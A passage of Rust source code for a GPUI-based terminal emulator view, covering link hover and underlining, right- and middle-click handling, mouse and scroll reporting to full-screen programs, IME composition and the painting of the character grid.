        let found = command.then(|| self.grid_point(position)).flatten().and_then(|(point, _)| {
            let target = self.link_at(point)?;
            let range = match &target {
                LinkTarget::Url(_) => self.url_range(point).or_else(|| self.word_range(point)),
                LinkTarget::Path(..) => self.word_range(point),
            }?;
            Some((range, target))
        });
        let (range, target) = match found {
            Some((range, target)) => (Some(range), Some(target)),
            None => (None, None),
        };
        if range != self.hover_link || target != self.hover_target {
            self.hover_link = range;
            self.hover_target = target;
            cx.notify();
        }
    }

    pub fn debug_hover(&self) -> (Option<(i32, usize, usize)>, Option<LinkTarget>) {
        (self.hover_link, self.hover_target.clone())
    }

    fn on_modifiers_changed(&mut self, event: &gpui::ModifiersChangedEvent, window: &mut Window, cx: &mut Context<Self>) {
        self.update_hover(window.mouse_position(), crate::keymap::link_modifier(&event.modifiers), cx);
    }

    /// Column range of the URL covering `point`.
    fn url_range(&self, point: GridPoint) -> Option<(i32, usize, usize)> {
        let backend = self.backend.as_ref()?;
        let term = backend.term.lock();
        let grid = term.grid();
        let text: Vec<char> = (0..grid.columns()).map(|c| grid[point.line][Column(c)].c).collect();
        url_ranges(&text)
            .into_iter()
            .find(|(start, end)| (*start..*end).contains(&point.column.0))
            .map(|(start, end)| (point.line.0, start, end))
    }

    /// Line and column range of the non-blank word at `point` (for the link underline).
    fn word_range(&self, point: GridPoint) -> Option<(i32, usize, usize)> {
        let backend = self.backend.as_ref()?;
        let term = backend.term.lock();
        let grid = term.grid();
        let row = &grid[point.line];
        let breaks = |c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '`' | '(' | ')' | '<' | '>' | '|');
        let mut start = point.column.0;
        while start > 0 && !breaks(row[Column(start - 1)].c) {
            start -= 1;
        }
        let mut end = point.column.0;
        while end < grid.columns() && !breaks(row[Column(end)].c) {
            end += 1;
        }
        Some((point.line.0, start, end))
    }

    /// Right click: Copy, Paste and Select All, as every terminal has them under the pointer.
    fn on_right_click(&mut self, event: &MouseDownEvent, window: &mut Window, cx: &mut Context<Self>) {
        use crate::context_menu::Item;
        window.focus(&self.focus_handle, cx);
        self.activate(cx);
        // A program that reads the mouse itself (vim, tmux, a full-screen agent) has its own use
        // for the button; Shift brings this menu up over it.
        if self.report_other_button(2, event) {
            return cx.stop_propagation();
        }
        self.restore_selection();
        let selected = self.backend.as_ref().and_then(|b| b.term.lock().selection_to_string()).is_some_and(|text| !text.is_empty());
        let view = cx.entity().downgrade();
        let item = |label: &'static str, run: fn(&mut Self, &mut Window, &mut Context<Self>)| {
            let view = view.clone();
            Item::new(crate::i18n::t(cx, label), move |window, cx| {
                let _ = view.update(cx, |this, cx| {
                    run(this, window, cx);
                    window.focus(&this.focus_handle, cx);
                    cx.notify();
                });
            })
        };
        let items = vec![
            item("input.copy", |this, _, cx| this.copy_selection(cx)).enabled(selected),
            item("input.paste", |this, window, cx| this.paste(&Paste, window, cx)),
            item("input.select_all", |this, window, cx| this.select_all(&SelectAll, window, cx)),
        ];
        crate::context_menu::open(event.position, items, window, cx);
        cx.stop_propagation();
    }

    /// Middle click (Linux): pastes what the pointer selected last, wherever that was. A program
    /// that reads the mouse itself (vim, a pager) keeps the click unless Shift is held.
    fn on_middle_click(&mut self, event: &MouseDownEvent, window: &mut Window, cx: &mut Context<Self>) {
        if self.report_other_button(1, event) {
            return cx.stop_propagation();
        }
        let Some(text) = crate::platform::primary::get(cx) else { return };
        window.focus(&self.focus_handle, cx);
        self.activate(cx);
        self.paste_text(&text);
        cx.stop_propagation();
        cx.notify();
    }

    /// Tells a program that reads the mouse of a right (2) or middle (1) press; false when none
    /// does, or Shift is held, and the press is Agentty's.
    fn report_other_button(&mut self, button: u8, event: &MouseDownEvent) -> bool {
        if !self.mouse_captured(event.modifiers.shift) {
            return false;
        }
        if let Some(cell) = self.viewport_cell(event.position) {
            self.other_button_reported = Some(button);
            self.report_mouse(button, cell, true);
        }
        true
    }

    fn on_other_mouse_up(&mut self, event: &MouseUpEvent, _: &mut Window, _: &mut Context<Self>) {
        if let Some(button) = self.other_button_reported.take() {
            if let Some(cell) = self.viewport_cell(event.position) {
                self.report_mouse(button, cell, false);
            }
        }
    }

    fn on_mouse_up(&mut self, event: &MouseUpEvent, _: &mut Window, cx: &mut Context<Self>) {
        self.last_mouse_up = Some((event.position, Instant::now()));
        if std::mem::take(&mut self.mouse_reporting) {
            self.last_mouse_cell = None;
            if let Some(cell) = self.viewport_cell(event.position) {
                self.report_mouse(0, cell, false);
            }
            return;
        }
        let dragged = std::mem::take(&mut self.selecting);
        self.restore_selection();
        let mut empty_selection = true;
        let mut selected = None;
        if let Some(backend) = &self.backend {
            let mut term = backend.term.lock();
            if term.selection.as_ref().is_some_and(|s| s.is_empty()) {
                term.selection = None;
            }
            empty_selection = term.selection.is_none();
            if dragged {
                selected = term.selection_to_string().filter(|text| !text.trim().is_empty());
            }
        }
        if let Some(text) = selected {
            crate::platform::primary::set(text.clone(), cx);
            cx.emit(TerminalEvent::Selected { text, at: event.position });
        }
        if empty_selection {
            self.kept_selection = None;
        } else {
            self.remember_selection();
        }
        cx.notify();
    }

    fn on_scroll(&mut self, event: &ScrollEvent, _: &mut Window, cx: &mut Context<Self>) {
        let Some(layout) = self.layout else { return };
        let delta = event.delta.pixel_delta(layout.line_height).y;
        self.scroll_remainder += delta / layout.line_height;
        let lines = self.scroll_remainder.trunc() as i32;
        if lines == 0 {
            return;
        }
        self.scroll_remainder -= lines as f32;

        let cell = self.viewport_cell(event.position);
        if !self.scroll_program(lines, event.modifiers.shift, cell) {
            if let Some(backend) = &self.backend {
                backend.term.lock().scroll_display(Scroll::Delta(lines));
            }
        }
        cx.notify();
    }

    /// Whether the program scrolls itself (Claude Code's full-screen UI, vim, less) rather than
    /// the terminal's scrollback.
    fn program_scrolls(&self, shift: bool) -> bool {
        let mode = self.mode();
        self.mouse_captured(shift) || (mode.contains(TermMode::ALT_SCREEN) && mode.contains(TermMode::ALTERNATE_SCROLL))
    }

    /// `lines` of wheel (positive: up) to a program that scrolls itself; false when it doesn't.
    fn scroll_program(&mut self, lines: i32, shift: bool, cell: Option<(usize, usize)>) -> bool {
        if self.mouse_captured(shift) {
            // Wheel as mouse buttons 4/5 (codes 64/65), one report per line.
            if let Some(cell) = cell {
                let button = if lines > 0 { 64 } else { 65 };
                for _ in 0..lines.unsigned_abs().min(20) {
                    self.report_mouse(button, cell, true);
                }
            }
            true
        } else if self.program_scrolls(shift) {
            // Full-screen apps without mouse reporting (less, vim) scroll with arrow keys.
            let arrow: &[u8] = if lines > 0 { b"\x1bOA" } else { b"\x1bOB" };
            // Bounded here too: a scroll request is never a long write, whatever reaches this point.
            self.write(arrow.repeat(lines.unsigned_abs().min(60) as usize));
            true
        } else {
            false
        }
    }

    /// A swipe on the remote page, for a program that scrolls itself: as the wheel over the
    /// middle of the screen. Anything else the page scrolls on its own copy of the scrollback,
    /// so the pane here stays where it is.
    pub fn remote_scroll(&mut self, lines: i32, cx: &mut Context<Self>) {
        let Some(size) = self.backend.as_ref().map(|b| b.size()) else { return };
        let cell = Some((size.columns / 2, size.lines / 2));
        if self.scroll_program(lines, false, cell) {
            cx.notify();
        }
    }
}

impl Render for TerminalView {
    fn render(&mut self, _: &mut Window, cx: &mut Context<Self>) -> impl IntoElement {
        let background = raw(terminal_theme(cx).background);
        let container = div().id("terminal").key_context("Terminal").track_focus(&self.focus_handle).size_full().bg(background);

        if let Some(error) = &self.error {
            let message = format!("Failed to start terminal: {error}");
            return container.p_4().flex().flex_col().gap_3().items_start().text_color(hex(Chrome::ERROR)).child(message).child(
                crate::ui::action_button(
                    "terminal-retry",
                    crate::i18n::t(cx, "terminal.retry"),
                    cx.listener(|view, _: &gpui::ClickEvent, _, cx| {
                        view.error = None;
                        view.spawn_attempts = 0;
                        view.spawned = false;
                        view.spawn(last_grid_size(), cx);
                        cx.notify();
                    }),
                ),
            );
        }

        container
            .on_action(cx.listener(Self::copy))
            .on_action(cx.listener(Self::cut))
            .on_action(cx.listener(Self::paste))
            .on_action(cx.listener(Self::clear))
            .on_action(cx.listener(Self::select_all))
            .on_key_down(cx.listener(Self::on_key_down))
            .on_drop(cx.listener(|this, paths: &gpui::ExternalPaths, _, cx| {
                this.drop_paths(paths.paths());
                cx.notify();
            }))
            .on_mouse_down(MouseButton::Left, cx.listener(Self::on_mouse_down))
            .on_mouse_down(MouseButton::Right, cx.listener(Self::on_right_click))
            .on_mouse_down(MouseButton::Middle, cx.listener(Self::on_middle_click))
            .on_mouse_move(cx.listener(Self::on_mouse_move))
            .on_modifiers_changed(cx.listener(Self::on_modifiers_changed))
            .on_hover(cx.listener(|this, hovered: &bool, _, cx| {
                if !hovered && this.hover_link.take().is_some() {
                    this.hover_target = None;
                    cx.notify();
                }
            }))
            .on_mouse_up(MouseButton::Left, cx.listener(Self::on_mouse_up))
            .on_mouse_up_out(MouseButton::Left, cx.listener(Self::on_mouse_up))
            .on_mouse_up(MouseButton::Right, cx.listener(Self::on_other_mouse_up))
            .on_mouse_up_out(MouseButton::Right, cx.listener(Self::on_other_mouse_up))
            .on_mouse_up(MouseButton::Middle, cx.listener(Self::on_other_mouse_up))
            .on_mouse_up_out(MouseButton::Middle, cx.listener(Self::on_other_mouse_up))
            .on_scroll(cx.listener(Self::on_scroll))
            .relative()
            .child(TerminalElement { view: cx.entity(), focus: self.focus_handle.clone() })
            .children(self.render_link_hint(cx))
    }
}

impl TerminalView {
    /// "⌘-click to open" label under the link the pointer is on.
    fn render_link_hint(&self, cx: &mut Context<Self>) -> Option<impl IntoElement> {
        let (layout, (line, start, _), target) = (self.layout?, self.hover_link?, self.hover_target.as_ref()?);
        let row = line + layout.display_offset as i32;
        let x = layout.origin.x - layout.bounds_origin.x + layout.cell_width * start as f32;
        let below = layout.origin.y - layout.bounds_origin.y + layout.line_height * (row + 1) as f32 + px(2.);
        // Above the link when it sits on the last rows.
        let y = if below + px(24.) > layout.bounds_height { below - layout.line_height - px(26.) } else { below };
        let label = match target {
            LinkTarget::Url(_) => crate::i18n::t(cx, "terminal.open_link"),
            LinkTarget::Path(path, _) if path.is_dir() => crate::i18n::t(cx, "terminal.open_folder"),
            LinkTarget::Path(..) => crate::i18n::t(cx, "terminal.open_file"),
        };
        // Kept inside the pane when the link sits near its right edge (a narrow split, a long translation).
        let width = px(label.chars().map(|c| if c.is_ascii() { 6.5 } else { 12. }).sum::<f32>() + 20.);
        let x = x.min(layout.bounds_width - width - px(4.)).max(px(4.));
        Some(
            div()
                .absolute()
                .left(x)
                .top(y.max(px(0.)))
                .whitespace_nowrap()
                .px_2()
                .py(px(3.))
                .rounded_md()
                .bg(hex(Chrome::OVERLAY))
                .border_1()
                .border_color(hex(Chrome::OVERLAY_BORDER))
                .shadow_md()
                .text_size(px(crate::ui::Type::SMALL))
                .font_family(".SystemUIFont")
                .text_color(hex(Chrome::BRIGHT))
                .child(label),
        )
    }
}

impl EntityInputHandler for TerminalView {
    fn text_for_range(&mut self, _: Range<usize>, _: &mut Option<Range<usize>>, _: &mut Window, _: &mut Context<Self>) -> Option<String> {
        None
    }

    fn selected_text_range(&mut self, _: bool, _: &mut Window, _: &mut Context<Self>) -> Option<UTF16Selection> {
        Some(UTF16Selection { range: 0..0, reversed: false })
    }

    fn marked_text_range(&self, _: &mut Window, _: &mut Context<Self>) -> Option<Range<usize>> {
        self.marked_text.as_ref().map(|t| 0..t.encode_utf16().count())
    }

    fn unmark_text(&mut self, _: &mut Window, cx: &mut Context<Self>) {
        self.marked_text = None;
        cx.notify();
    }

    fn replace_text_in_range(&mut self, _: Option<Range<usize>>, text: &str, window: &mut Window, cx: &mut Context<Self>) {
        // A finished syllable can come with the next one already begun (한 + ㄴ): that one stays
        // marked, so it is shown and keys wait for it (see `platform::ime`).
        self.marked_text = crate::platform::ime::pending_composition(window);
        // An agent's prompt reads keys, not text: AltGr's characters go as AltGr key presses.
        #[cfg(windows)]
        if let Some(bytes) = keys::altgr_text(text).filter(|_| self.live_agent.is_some()) {
            self.write_user_input(bytes);
            return cx.notify();
        }
        self.write_user_input(text.as_bytes().to_vec());
        cx.notify();
    }

    fn replace_and_mark_text_in_range(
        &mut self,
        _: Option<Range<usize>>,
        new_text: &str,
        _: Option<Range<usize>>,
        _: &mut Window,
        cx: &mut Context<Self>,
    ) {
        self.marked_text = (!new_text.is_empty()).then(|| new_text.to_string());
        cx.notify();
    }

    fn bounds_for_range(&mut self, _: Range<usize>, _: Bounds<Pixels>, _: &mut Window, _: &mut Context<Self>) -> Option<Bounds<Pixels>> {
        let layout = self.layout?;
        let (col, row) = layout.cursor;
        Some(Bounds::new(
            point(layout.origin.x + layout.cell_width * col as f32, layout.origin.y + layout.line_height * row as f32),
            size(layout.cell_width, layout.line_height),
        ))
    }

    fn character_index_for_point(&mut self, _: Point<Pixels>, _: &mut Window, _: &mut Context<Self>) -> Option<usize> {
        None
    }
}

// ---------------------------------------------------------------------------------------------
// Painting
// ---------------------------------------------------------------------------------------------

/// What drawing a grid needs from the settings, so a repaint does not copy the rest of them.
struct GridPrefs {
    font_size: f32,
    font_family: String,
    letter_spacing: f32,
    line_height: f32,
    padding: f32,
    bold_text: bool,
    cursor_shape: crate::settings::CursorShapeSetting,
}

struct TerminalElement {
    view: Entity<TerminalView>,
    focus: FocusHandle,
}

/// Shaped pieces of text with the place each one is painted.
type PositionedGlyphs = Vec<(Point<Pixels>, ShapedLine)>;

struct Frame {
    hitbox: Hitbox,
    backgrounds: Vec<PaintQuad>,
    lines: Vec<(Point<Pixels>, ShapedLine)>,
    /// Underlines and strikethroughs, drawn over the text across the cells they belong to.
    decorations: Vec<PaintQuad>,
    cursor: Option<PaintQuad>,
    cursor_text: Option<(Point<Pixels>, ShapedLine)>,
    /// IME composition: the backdrop that hides the cells under it, then one shaped glyph per
    /// cell position (the composition sits on the terminal grid, like everything else).
    marked: Option<(PaintQuad, PositionedGlyphs)>,
    line_height: Pixels,
}

impl IntoElement for TerminalElement {
    type Element = Self;
    fn into_element(self) -> Self {
        self
    }
}

#[derive(Clone, Copy, PartialEq)]
struct CellStyle {
    fg: Hsla,
    bold: bool,
    italic: bool,
    underline: bool,
    strike: bool,
    symbol: bool,
}

/// Nerd Font / Powerline glyphs live in Private Use Areas; they are drawn with the bundled
/// symbols font so prompts like Powerlevel10k and Starship render instead of showing boxes.
fn is_symbol_glyph(ch: char) -> bool {
    matches!(ch as u32, 0xe000..=0xf8ff | 0xf0000..=0xffffd | 0x100000..=0x10fffd | 0x23fb..=0x23fe | 0x2b58)
}

impl Element for TerminalElement {
    type RequestLayoutState = ();
    type PrepaintState = Frame;

    fn id(&self) -> Option<ElementId> {
        None
    }

    fn source_location(&self) -> Option<&'static core::panic::Location<'static>> {
        None
    }

    fn request_layout(
        &mut self,
        _: Option<&GlobalElementId>,
        _: Option<&gpui::InspectorElementId>,
        window: &mut Window,
        cx: &mut App,
    ) -> (LayoutId, ()) {
        let mut style = Style::default();
        style.size.width = relative(1.).into();
        style.size.height = relative(1.).into();
        (window.request_layout(style, [], cx), ())
    }

    fn prepaint(
        &mut self,
        _: Option<&GlobalElementId>,
        _: Option<&gpui::InspectorElementId>,
        bounds: Bounds<Pixels>,
        _: &mut (),
        window: &mut Window,
        cx: &mut App,
    ) -> Frame {
        let hitbox = window.insert_hitbox(bounds, HitboxBehavior::Normal);
        // Only the handful of values a grid of text needs, taken out one at a time. This runs for
        // every visible terminal on every repaint — every keystroke echoed, every burst an agent
        // prints — and the settings also hold the recent folders, the aliases, the saved layout and
        // more, so copying the lot of it here was work done sixty times a second for nothing.
        let font_family = crate::settings::terminal_font(cx);
        let prefs = {
            let settings = settings(cx);
            GridPrefs {
                font_size: settings.font_size,
                font_family,
                letter_spacing: settings.letter_spacing,
                line_height: settings.line_height,
                padding: settings.padding,
                bold_text: settings.bold_text,
                cursor_shape: settings.cursor_shape,
            }
        };
        let theme = terminal_theme(cx).clone();
        let font_size = px(prefs.font_size);
        let base_font = font(prefs.font_family.clone());
        let symbol_font = font(SYMBOLS_FONT);
        let text_system = window.text_system().clone();
        let font_id = text_system.resolve_font(&base_font);
        // Cell metrics like Ghostty: advance width and the font's natural height (ascent + descent),
        // snapped to device pixels so the grid stays crisp and Powerline glyphs meet exactly.
        let scale = window.scale_factor();
        let snap = |value: Pixels| px((f32::from(value) * scale).round() / scale);
        // The grid's cell carries the tracking: widening it spaces the text without moving glyphs
        // off their columns, which is what a terminal needs (per-glyph tracking would break them).
        let advance = text_system.advance(font_id, font_size, 'm').map(|s| s.width).unwrap_or(px(8.));
        let cell_width = snap(advance + px(prefs.letter_spacing.clamp(0., 8.)));
        let natural = text_system.ascent(font_id, font_size) + text_system.descent(font_id, font_size).abs();
        let line_height = snap(natural * prefs.line_height).max(px(1.));
        let padding = px(prefs.padding);
        let origin = point(bounds.origin.x + padding, bounds.origin.y + padding / 2.);

        let grid = GridSize {
            columns: (((bounds.size.width - padding * 2.) / cell_width).floor() as usize).max(2),
            lines: (((bounds.size.height - padding) / line_height).floor() as usize).max(1),
            cell_width: f32::from(cell_width) as u16,
            cell_height: f32::from(line_height) as u16,
        };

        LAST_GRID.with(|g| g.set(grid));
        let focused = self.focus.is_focused(window);
        let mut frame = Frame {
            hitbox,
            backgrounds: Vec::new(),
            lines: Vec::new(),
            decorations: Vec::new(),
            cursor: None,
            cursor_text: None,
            marked: None,
            line_height,
        };

        let view = self.view.clone();
        let (marked_text, cursor_visible, search, hover_link) = {
            let v = view.read(cx);
            (v.marked_text.clone(), v.cursor_visible || !focused, v.search.clone(), v.hover_link)
        };
        let Some(term_handle) = view.update(cx, |view, cx| {
            if !view.spawned {
                view.spawn(grid, cx);
            }
            // While the remote page is looking at this terminal, its size is the page's.
            view.own_grid = Some(grid);
            let grid = match view.remote_size {
                Some((columns, lines)) => GridSize { columns, lines, ..grid },
                None => grid,
            };
            if let Some(backend) = view.backend.as_mut() {
                backend.resize(grid);
            }
            view.restore_selection();
            view.backend.as_ref().map(|backend| backend.term.clone())
        }) else {
            return frame;
        };

        let term = term_handle.lock();
        // URLs on screen are drawn blue (and underlined), like links.
        let link_color = hex(Chrome::BLUE);
        // Which cells are part of an address, so they can be underlined. Every row is looked at on
        // every repaint, so a row is only copied out once it is known to hold one: almost none do,
        // and reading the cells for `://` in place costs nothing to allocate.
        let url_cells: std::collections::HashSet<(i32, usize)> = {
            let grid = term.grid();
            let offset = grid.display_offset() as i32;
            let columns = grid.columns();
            let mut cells = std::collections::HashSet::new();
            let mut text: Vec<char> = Vec::new();
            for row in 0..grid.screen_lines() as i32 {
                let line = Line(row - offset);
                let mut previous = ['\0'; 2];
                let mut has_scheme = false;
                for column in 0..columns {
                    let c = grid[line][Column(column)].c;
                    if previous == [':', '/'] && c == '/' {
                        has_scheme = true;
                        break;
                    }
                    previous = [previous[1], c];
                }
                if !has_scheme {
                    continue;
                }
                // The same buffer every time: a screen full of addresses would otherwise be a
                // fresh allocation per row.
                text.clear();
                text.extend((0..columns).map(|c| grid[line][Column(c)].c));
                for (start, end) in url_ranges(&text) {
                    cells.extend((start..end).map(|c| (line.0, c)));
                }
            }
            cells
        };
        let content = term.renderable_content();
        let colors = content.colors;
        let display_offset = content.display_offset;
        let selection = content.selection;
        let default_bg = raw(theme.background);

        let make_run = |len: usize, style: CellStyle| TextRun {
            len,
            font: if style.symbol {
                symbol_font.clone()
            } else {
                gpui::Font {
                    // With "bold text" on, ordinary text is already bold, so what the terminal
                    // itself marks bold has to go a step heavier to stay tellable apart.
                    weight: match (prefs.bold_text, style.bold) {
                        (false, false) => FontWeight::NORMAL,
                        (false, true) | (true, false) => FontWeight::BOLD,
                        (true, true) => FontWeight::BLACK,
                    },
                    style: if style.italic { FontStyle::Italic } else { FontStyle::Normal },
                    ..base_font.clone()
                }
            },
            color: style.fg,
            background_color: None,
            underline: style.underline.then(|| UnderlineStyle { color: Some(style.fg), thickness: px(1.), wavy: false }),
            strikethrough: style.strike.then(|| StrikethroughStyle { color: Some(style.fg), thickness: px(1.) }),
        };

        // Pending text segment: (row, start column, end column exclusive, text, style).
        let mut segment: Option<(usize, usize, usize, String, CellStyle)> = None;
        let mut segment_end = 0;
        let flush = |segment: &mut Option<(usize, usize, usize, String, CellStyle)>, frame: &mut Frame, cells: usize| {
            if let Some((row, col, end, text, style)) = segment.take() {
                if text.trim().is_empty() && !style.underline && !style.strike {
                    return;
                }
                // Underline and strikethrough are drawn below, not by the text run: see there.
                let run = TextRun { underline: None, strikethrough: None, ..make_run(text.len(), style) };
                // Wide glyphs (CJK) are drawn alone and centered in their two cells.
                let force = (cells == 1).then_some(cell_width);
                let shaped = text_system.shape_line(SharedString::from(text), font_size, &[run], force);
                let slack = if cells > 1 { ((cell_width * cells as f32) - shaped.width).max(px(0.)) / 2. } else { px(0.) };
                let pos = point(origin.x + cell_width * col as f32 + slack, origin.y + line_height * row as f32);
                // A run's own underline ends where the font's advances add up to, but the glyphs sit
                // on the grid, and a cell is a little wider than the advance (rounded to whole
                // pixels, plus letter spacing). The gap adds up along the run: on a long link the
                // underline stopped several pixels short of the last letter. These span the cells.
                if style.underline || style.strike {
                    let x = origin.x + cell_width * col as f32;
                    let top = origin.y + line_height * row as f32;
                    // Where GPUI itself would put them, measured from the same baseline.
                    let baseline = (line_height - shaped.ascent - shaped.descent) / 2. + shaped.ascent;
                    let width = cell_width * end.saturating_sub(col) as f32;
                    if style.underline {
                        let y = top + baseline + shaped.descent * 0.618;
                        frame.decorations.push(fill(Bounds::new(point(x, y), size(width, px(1.))), style.fg));
                    }
                    if style.strike {
                        let y = top + (shaped.ascent * 0.5 + baseline) * 0.5;
                        frame.decorations.push(fill(Bounds::new(point(x, y), size(width, px(1.))), style.fg));
                    }
                }
                frame.lines.push((pos, shaped));
            }
        };
        // Pending background span: (row, start column, end column exclusive, color).
        let mut bg_span: Option<(usize, usize, usize, Hsla)> = None;
        let push_bg = |span: Option<(usize, usize, usize, Hsla)>, frame: &mut Frame| {
            if let Some((row, start, end, color)) = span {
                let bounds = Bounds::new(
                    point(origin.x + cell_width * start as f32, origin.y + line_height * row as f32),
                    size(cell_width * (end - start) as f32, line_height),
                );
                frame.backgrounds.push(fill(bounds, color));
            }
        };

        let cursor_point = content.cursor.point;
        let cursor_shape = match (content.cursor.shape, prefs.cursor_shape) {
            // Programs that request a specific shape win; otherwise use the user's preference.
            (CursorShape::Block, CursorShapeSetting::Beam) => CursorShape::Beam,
            (CursorShape::Block, CursorShapeSetting::Underline) => CursorShape::Underline,
            (shape, _) => shape,
        };
        for indexed in content.display_iter {
            let row = (indexed.point.line.0 + display_offset as i32) as usize;
            let col = indexed.point.column.0;
            let cell = indexed.cell;
            if cell.flags.contains(Flags::WIDE_CHAR_SPACER) {
                continue;
            }
            let wide = cell.flags.contains(Flags::WIDE_CHAR);
            let width = if wide { 2 } else { 1 };

            let mut fg = resolve_color(cell.fg, colors, &theme, cell.flags.contains(Flags::BOLD));
            let mut bg = resolve_color(cell.bg, colors, &theme, false);
            if cell.flags.contains(Flags::INVERSE) {
                std::mem::swap(&mut fg, &mut bg);
            }
            if cell.flags.contains(Flags::DIM) {
                fg.a *= 0.66;
            }
            if let Some((matches, current)) = &search {
                if let Some(index) = matches.iter().position(|m| m.contains(&indexed.point)) {
                    bg = if index == *current { gpui::rgba(0xe8a33dff).into() } else { gpui::rgba(0xe8a33d59).into() };
                    if index == *current {
                        fg = raw(0x1b1b1b);
                    }
                }
            }
            if selection.is_some_and(|s| s.contains(indexed.point)) {
                bg = raw(theme.selection);
            }

            let bg_visible = bg != default_bg;
            match &mut bg_span {
                Some((r, _, end, color)) if *r == row && *end == col && *color == bg && bg_visible => *end += width,
                _ => {
                    push_bg(bg_span.take(), &mut frame);
                    if bg_visible {
                        bg_span = Some((row, col, col + width, bg));
                    }
                }
            }

            let mut ch = cell.c;
            if cell.flags.contains(Flags::HIDDEN) || ch == '\0' || ch == '\t' {
                ch = ' ';
            }
            let symbol = is_symbol_glyph(ch);
            let in_url = url_cells.contains(&(indexed.point.line.0, col));
            let hovered = hover_link.is_some_and(|(line, start, end)| line == indexed.point.line.0 && (start..end).contains(&col));
            if in_url && !selection.is_some_and(|s| s.contains(indexed.point)) {
                fg = link_color;
            }
            let style = CellStyle {
                fg,
                bold: cell.flags.contains(Flags::BOLD),
                italic: cell.flags.contains(Flags::ITALIC),
                underline: cell.flags.intersects(Flags::ALL_UNDERLINES) || hovered,
                strike: cell.flags.contains(Flags::STRIKEOUT),
                symbol,
            };
            let isolated = wide || symbol;
            let continues = matches!(&segment, Some((r, _, _, _, s)) if !isolated && *r == row && *s == style && segment_end == col);
            segment_end = col + width;
            if continues {
                if let Some((_, _, end, text, _)) = segment.as_mut() {
                    *end = col + width;
                    text.push(ch);
                    cell.zerowidth().into_iter().flatten().for_each(|z| text.push(*z));
                }
            } else {
                flush(&mut segment, &mut frame, 1);
                let mut text = ch.to_string();
                cell.zerowidth().into_iter().flatten().for_each(|z| text.push(*z));
                segment = Some((row, col, col + width, text, style));
                if isolated {
                    flush(&mut segment, &mut frame, width);
                }
            }

            // While composing (IME), the underlined composition stands in for the cursor.
            if indexed.point == cursor_point && cursor_shape != CursorShape::Hidden && cursor_visible && marked_text.is_none() {
                let cursor_bounds = Bounds::new(
                    point(origin.x + cell_width * col as f32, origin.y + line_height * row as f32),
                    size(cell_width * width as f32, line_height),
                );
                let color = raw(theme.cursor);
                frame.cursor = Some(match (focused, cursor_shape) {
                    (false, _) | (true, CursorShape::HollowBlock) => outline(cursor_bounds, color, BorderStyle::Solid),
                    (true, CursorShape::Beam) => fill(Bounds::new(cursor_bounds.origin, size(px(2.), line_height)), color),
                    (true, CursorShape::Underline) => fill(
                        Bounds::new(point(cursor_bounds.origin.x, cursor_bounds.bottom() - px(2.)), size(cursor_bounds.size.width, px(2.))),
                        color,
                    ),
                    (true, _) => {
                        if ch != ' ' {
                            let run = make_run(ch.len_utf8(), CellStyle { fg: default_bg, ..style });
                            let shaped = text_system.shape_line(ch.to_string().into(), font_size, &[run], None);
                            frame.cursor_text = Some((cursor_bounds.origin, shaped));
                        }
                        fill(cursor_bounds, color)
                    }
                });
            }
        }
        flush(&mut segment, &mut frame, 1);
        push_bg(bg_span.take(), &mut frame);

        let cursor_row = (cursor_point.line.0 + display_offset as i32).max(0) as usize;
        let cursor_col = cursor_point.column.0;
        // What is being composed is drawn on the grid, where the program will put it.
        //
        // A shell puts what it is handed at the cursor, so the cursor is the right place — even
        // mid-line, where a composition covering the text after it is what every terminal does.
        //
        // A program that draws its own input box is different: it leaves the terminal cursor
        // wherever it last wrote, far from the line being typed on, and a composition placed there
        // lands on top of what it already echoed. Such a program hides the terminal cursor and
        // draws its own, and that is the signal — a hidden cursor is not a caret, so the
        // composition goes after the last thing written on that line instead of in a cell that is
        // already spoken for.
        if let Some(text) = marked_text {
            let grid = term.grid();
            let start = if cursor_shape == CursorShape::Hidden {
                let line = Line(cursor_row as i32 - display_offset as i32);
                let mut last = None;
                for column in 0..grid.columns() {
                    let c = grid[line][Column(column)].c;
                    if c != ' ' && c != '\0' {
                        last = Some(column);
                    }
                }
                // The right-hand edge of a box is not text: a composition belongs inside it.
                let border = |c: char| matches!(c as u32, 0x2500..=0x259F);
                let mut end = last.map_or(cursor_col, |column| column + 1);
                while end > 0 && border(grid[line][Column(end - 1)].c) {
                    end -= 1;
                }
                end
            } else {
                cursor_col
            };
            let fg = raw(theme.foreground);
            // Shaped whole, never a glyph at a time. An input method hands over a syllable still
            // being built as its separate jamo (한 arrives as ᄒ ᅡ ᆫ); shaping the string is what
            // puts them back together. Shaping each character on its own draws three letters side
            // by side instead of one.
            let run = TextRun {
                len: text.len(),
                font: base_font.clone(),
                color: fg,
                background_color: None,
                underline: Some(UnderlineStyle { color: Some(fg), thickness: px(1.), wavy: false }),
                strikethrough: None,
            };
            let shaped = text_system.shape_line(SharedString::from(text), font_size, &[run], None);
            let pos = point(origin.x + cell_width * start as f32, origin.y + line_height * cursor_row as f32);
            // The cells underneath are hidden, so nothing shows through from behind.
            let backdrop = fill(Bounds::new(pos, size(shaped.width, line_height)), raw(theme.background));
            let glyphs = vec![(pos, shaped)];
            frame.marked = Some((backdrop, glyphs));
        }
        drop(term);

        view.update(cx, |view, _| {
            view.layout = Some(Layout {
                bounds_origin: bounds.origin,
                bounds_width: bounds.size.width,
                bounds_height: bounds.size.height,
                origin,
                cell_width,
                line_height,
                display_offset,
                cursor: (cursor_col, cursor_row),
            });
            // A composition belongs to the pane the keyboard is in. When focus goes elsewhere the
            // input method drops it without telling us, and what is left would be drawn over the
            // program's own text for as long as the pane stays open.
            if view.focused && !focused {
                view.marked_text = None;
            }
            view.focused = focused;
            view.window_active = window.is_window_active();
            view.painted_at = Some(std::time::Instant::now());
        });
        frame
    }

    fn paint(
        &mut self,
        _: Option<&GlobalElementId>,
        _: Option<&gpui::InspectorElementId>,
        bounds: Bounds<Pixels>,
        _: &mut (),
        frame: &mut Frame,
        window: &mut Window,
        cx: &mut App,
    ) {
        window.handle_input(&self.focus, super::keys_first::KeysFirst(ElementInputHandler::new(bounds, self.view.clone())), cx);
        let over_link = self.view.read(cx).hover_link.is_some();
        window.set_cursor_style(if over_link { CursorStyle::PointingHand } else { CursorStyle::IBeam }, &frame.hitbox);

        // Clipped to the pane: while the remote page sizes this terminal (`remote_size`), its grid
        // can be larger than the pane, and must not spill over its neighbours.
        window.with_content_mask(Some(gpui::ContentMask { bounds }), |window| {
            window.paint_layer(bounds, |window| {
                for quad in frame.backgrounds.drain(..) {
                    window.paint_quad(quad);
                }
                for (origin, line) in &frame.lines {
                    let _ = line.paint(*origin, frame.line_height, gpui::TextAlign::Left, None, window, cx);
                }
                for quad in frame.decorations.drain(..) {
                    window.paint_quad(quad);
